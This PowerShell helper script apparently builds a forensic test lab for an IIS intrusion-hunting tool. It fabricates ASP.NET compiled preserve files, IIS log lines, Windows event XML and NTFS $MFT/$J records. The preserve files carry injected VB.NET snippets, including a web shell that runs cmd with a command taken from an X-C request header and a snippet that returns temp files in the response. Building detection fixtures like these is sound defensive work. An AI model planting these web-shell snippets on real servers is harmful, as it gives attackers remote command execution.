# Shared helpers for the NemesIIS Hunter tests and the lab builders.
# Dot-source it:  . (Join-Path $PSScriptRoot "Lib\NemesIIS-Helpers.ps1")
# All attack commands are text only: nothing here is ever started.

$ls = [string][char]0x2028; $lq = [string][char]0x201c; $rq = [string][char]0x201d
$hdr = '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status time-taken'
$tail = '/.../.../.../.../.../.../.../.../Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f/default.aspx'
$script:LabT0 = [datetime]::SpecifyKind([datetime]'2026-11-20', 'Utc')
function At([string]$Time) { $script:LabT0.Add([timespan]$Time) }

function Code($k, $name) {
    switch ($k) {
        'M' { "Dim r=HttpContext.Current.Response${ls}r.Write(${lq}NEMESIIS_XD${rq})${ls}r.Write(System.Environment.MachineName)${ls}r.End" }
        'C' { "Dim r=HttpContext.Current.Response${ls}System.Diagnostics.Process.Start(${lq}cmd${rq},HttpContext.Current.Request.Headers(${lq}X-C${rq}))${ls}r.Write(${lq}OK${rq})${ls}r.End" }
        'R' { "Dim r=HttpContext.Current.Response${ls}On Error Resume Next${ls}r.BinaryWrite(System.IO.File.ReadAllBytes(System.IO.Path.GetTempPath()&${lq}$name${rq}))${ls}r.End" }
    }
}

function Add-Compiled($d, $name, $code, $id, $utc) {
    $idPart = if ($id) { "'$id" } else { '' }
    $vp = [Security.SecurityElement]::Escape("/x${ls}Shared Sub New${ls}$code${ls}End Sub${ls}$idPart$tail")
    $p = "$d\c\$name"
    [IO.File]::WriteAllText($p, "<?xml version=`"1.0`" encoding=`"utf-8`"?>`r`n<preserve resultType=`"3`" virtualPath=`"$vp`" hash=`"1`" assembly=`"App_Web_x`" />")
    [IO.File]::SetLastWriteTimeUtc($p, $utc)
}
function LogLine($utc, $uri, $st = 200, $ip = '203.0.113.10') { "$($utc.ToString('yyyy-MM-dd HH:mm:ss')) 10.0.0.5 GET $uri - 80 - $ip python - $st 0 0 15" }

function Ev($chan, $id, $time, $fields, $execPid = 4) {
    $script:rec++
    $data = @($fields.Keys | % { "<Data Name='$_'>$([Security.SecurityElement]::Escape($fields[$_]))</Data>" }) -join ''
    "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='x'/><EventID>$id</EventID><TimeCreated SystemTime='2026-11-20T$($time)0000Z'/><EventRecordID>$script:rec</EventRecordID><Execution ProcessID='$execPid' ThreadID='1'/><Channel>$chan</Channel><Computer>WEB1</Computer></System><EventData>$data</EventData></Event>"
}

function P4688($time, $newPid, $name, $ppid, $parent, $cmd) { Ev 'Security' 4688 $time ([ordered]@{ SubjectUserName = 'DefaultAppPool'; SubjectDomainName = 'IIS APPPOOL'; NewProcessId = $newPid; NewProcessName = $(if ($name -match '\\') { $name } else { "$sys32\$name" }); ProcessId = $ppid; CommandLine = $cmd; ParentProcessName = $parent }) }

function S1($time, $n, $image, $cmd, $user, $pn, $pimage, $pcmd, $puser) { Ev $sm 1 $time ([ordered]@{ ProcessGuid = "{$n}"; ProcessId = "$n"; Image = $image; CommandLine = $cmd; User = $user; ParentProcessGuid = "{$pn}"; ParentImage = $pimage; ParentCommandLine = $pcmd; ParentUser = $puser }) }

function J($rows, [switch]$Pretty) { @($rows | % { $_ | ConvertTo-Json -Depth 5 -Compress:(-not $Pretty) }) }

function Sec($time, $newPid, $image, $cmd, $ppid, $pimage, $target = '-') { Ev 'Security' 4688 $time ([ordered]@{ SubjectUserName = 'DefaultAppPool'; SubjectDomainName = 'IIS APPPOOL'; SubjectLogonId = '0x25e33e'; NewProcessId = ('0x{0:x}' -f $newPid); NewProcessName = $image; ProcessId = ('0x{0:x}' -f $ppid); CommandLine = $cmd; ParentProcessName = $pimage; TargetUserName = $target; TargetDomainName = $(if ($target -ne '-') { 'WORKGROUP' } else { '-' }) }) }

Add-Type -TypeDefinition @'
using System; using System.IO; using System.Text; using System.Collections.Generic;
public class FakeNtfs {      // writes the same made-up files as a real $MFT and $J, and as MFTECmd CSV
    List<byte[]> mft = new List<byte[]>(); MemoryStream j = new MemoryStream(); long usn = 4096;
    StringBuilder mftCsv = new StringBuilder("EntryNumber,SequenceNumber,InUse,ParentEntryNumber,ParentSequenceNumber,ParentPath,FileName,Extension,FileSize,IsDirectory,IsAds,SI<FN,Created0x10,Created0x30,LastModified0x10,ZoneIdContents\r\n");
    StringBuilder jCsv = new StringBuilder("Name,Extension,EntryNumber,SequenceNumber,ParentEntryNumber,ParentSequenceNumber,ParentPath,UpdateSequenceNumber,UpdateTimestamp,UpdateReasons,FileAttributes\r\n");
    Dictionary<int, string> dirs = new Dictionary<int, string>(); Dictionary<int, int> seqs = new Dictionary<int, int>();
    static void P(byte[] b, int o, ulong v, int n) { for (int i = 0; i < n; i++) b[o + i] = (byte)(v >> (8 * i)); }
    static ulong Ref(int e, int s) { return (ulong)(uint)e | ((ulong)(uint)s << 48); }
    static string T(DateTime t) { return t.ToString("yyyy-MM-dd HH:mm:ss.fffffff", System.Globalization.CultureInfo.InvariantCulture); }
    static int Attr(byte[] r, int o, uint type, byte[] c, int id) {
        int len = (0x18 + c.Length + 7) & ~7; P(r, o, type, 4); P(r, o + 4, (ulong)len, 4); P(r, o + 0x0E, (ulong)id, 2); P(r, o + 0x10, (ulong)c.Length, 4); P(r, o + 0x14, 0x18, 2);
        Array.Copy(c, 0, r, o + 0x18, c.Length); return o + len;
    }
    public void Dir(int e, int parent, string name, DateTime t) { dirs[e] = e == 5 ? "." : dirs[parent] + "\\" + name; seqs[e] = e == 5 ? 5 : 1; File(e, seqs[e], true, true, parent, name, t, t); }
    public void File(int e, int s, bool used, bool dir, int parent, string name, DateTime si, DateTime fnc) {
        while (mft.Count <= e) mft.Add(new byte[1024]);
        byte[] r = new byte[1024]; mft[e] = r; Encoding.ASCII.GetBytes("FILE").CopyTo(r, 0); P(r, 4, 0x30, 2); P(r, 6, 3, 2); P(r, 0x10, (ulong)s, 2); P(r, 0x12, 1, 2); P(r, 0x14, 0x38, 2);
        P(r, 0x16, (ulong)((used ? 1 : 0) | (dir ? 2 : 0)), 2); P(r, 0x1C, 1024, 4); P(r, 0x28, 9, 2); P(r, 0x2C, (ulong)e, 4);
        byte[] a = new byte[72]; for (int i = 0; i < 4; i++) P(a, 8 * i, (ulong)si.ToFileTimeUtc(), 8); P(a, 32, dir ? 0x10u : 0x20u, 4);
        byte[] n = Encoding.Unicode.GetBytes(name); byte[] fn = new byte[66 + n.Length]; P(fn, 0, Ref(parent, seqs[parent]), 8); for (int i = 0; i < 4; i++) P(fn, 8 + 8 * i, (ulong)fnc.ToFileTimeUtc(), 8);
        P(fn, 56, dir ? 0x10000000u : 0x20u, 4); fn[64] = (byte)name.Length; fn[65] = 3; n.CopyTo(fn, 66);
        int o = Attr(r, 0x38, 0x10, a, 0); o = Attr(r, o, 0x30, fn, 1); if (!dir) o = Attr(r, o, 0x80, Encoding.ASCII.GetBytes("MZ hello"), 2);
        P(r, o, 0xFFFFFFFF, 4); P(r, 0x18, (ulong)(o + 8), 4); P(r, 0x30, 1, 2); for (int i = 0; i < 2; i++) { Array.Copy(r, 510 + 512 * i, r, 0x32 + 2 * i, 2); P(r, 510 + 512 * i, 1, 2); }
        mftCsv.Append(e + "," + s + "," + used + "," + parent + "," + seqs[parent] + "," + dirs[parent] + "," + name + "," + Path.GetExtension(name) + "," + (dir ? 0 : 8) + "," + dir + ",False," + (si < fnc) + "," + T(si) + "," + (si == fnc ? "" : T(fnc)) + "," + T(si) + ",\r\n");
    }
    public void Usn(DateTime t, int e, int s, int parent, string name, uint reason) {
        byte[] n = Encoding.Unicode.GetBytes(name); int len = (60 + n.Length + 7) & ~7; byte[] b = new byte[len];
        P(b, 0, (ulong)len, 4); P(b, 4, 2, 2); P(b, 8, Ref(e, s), 8); P(b, 16, Ref(parent, seqs[parent]), 8); P(b, 24, (ulong)usn, 8); P(b, 32, (ulong)t.ToFileTimeUtc(), 8); P(b, 40, reason, 4); P(b, 52, 0x20, 4);
        P(b, 56, (ulong)n.Length, 2); P(b, 58, 60, 2); n.CopyTo(b, 60); j.Write(b, 0, len);
        var w = new List<string>(); uint[] bits = { 1, 2, 0x100, 0x200, 0x1000, 0x2000, 0x80000000 }; string[] names = { "DataOverwrite", "DataExtend", "FileCreate", "FileDelete", "RenameOldName", "RenameNewName", "Close" };
        for (int i = 0; i < bits.Length; i++) if ((reason & bits[i]) != 0) w.Add(names[i]);
        jCsv.Append(name + "," + Path.GetExtension(name) + "," + e + "," + s + "," + parent + "," + seqs[parent] + "," + dirs[parent] + "," + usn + "," + T(t) + "," + string.Join("|", w.ToArray()) + ",Archive\r\n"); usn += len;
    }
    public void New(DateTime t, int e, int s, int parent, string name) { Usn(t, e, s, parent, name, 0x100); Usn(t.AddMilliseconds(20), e, s, parent, name, 0x80000102); Usn(t.AddMilliseconds(40), e, s, parent, name, 2); Usn(t.AddMilliseconds(60), e, s, parent, name, 0x80000002); }
    public void Delete(DateTime t, int e, int s, int parent, string name) { Usn(t, e, s, parent, name, 0x80000200); }
    public void Lost(int e, int s, string name, DateTime si, DateTime fnc) { dirs[5000] = ".\\PathUnknown\\Directory with ID 0x00001388-00000001"; seqs[5000] = 1; File(e, s, false, false, 5000, name, si, fnc); }
    public void Save(string folder) { Directory.CreateDirectory(folder + "\\$Extend"); using (var f = System.IO.File.Create(folder + "\\$MFT")) foreach (var r in mft) f.Write(r, 0, 1024); System.IO.File.WriteAllBytes(folder + "\\$Extend\\$J", j.ToArray()); }
    public void SaveCsv(string folder) { Directory.CreateDirectory(folder); System.IO.File.WriteAllText(folder + "\\1_$MFT_Output.csv", mftCsv.ToString(), Encoding.UTF8); System.IO.File.WriteAllText(folder + "\\2_$J_Output.csv", jCsv.ToString(), Encoding.UTF8); }
}
'@